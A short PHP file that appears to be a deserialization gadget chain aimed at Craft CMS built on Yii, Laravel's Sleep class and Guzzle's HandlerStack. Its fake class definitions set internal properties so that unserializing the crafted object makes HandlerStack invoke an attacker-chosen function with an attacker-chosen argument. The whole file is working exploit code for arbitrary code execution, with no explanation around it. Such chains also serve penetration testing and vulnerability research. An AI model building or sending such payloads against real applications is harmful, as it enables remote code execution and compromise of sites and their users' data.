<?php

namespace Illuminate\Support
{
    class Sleep
    {
        public $duration;

        public function __construct($function, $parameter)
        {
            $this->duration = new \craft\assetpreviews\Video($function, $parameter);
        }
    }
}

namespace yii\base
{
    class Component
    {
        private $_events;

        public function __construct($function, $parameter)
        {
            $this->_events = [
                'defineBehaviors' => [
                    [[new \GuzzleHttp\HandlerStack($function, $parameter), 'resolve'], null]
                ]
            ];
        }
    }
}

namespace craft\assetpreviews
{
    class Video extends \yii\base\Component
    {
    }
}

namespace GuzzleHttp
{
    class HandlerStack
    {
        private $handler;
        private $stack;
        private $cached;

        public function __construct($function, $parameter)
        {
            $this->handler = $parameter;
            $this->stack = [[$function]];
        }
    }
}
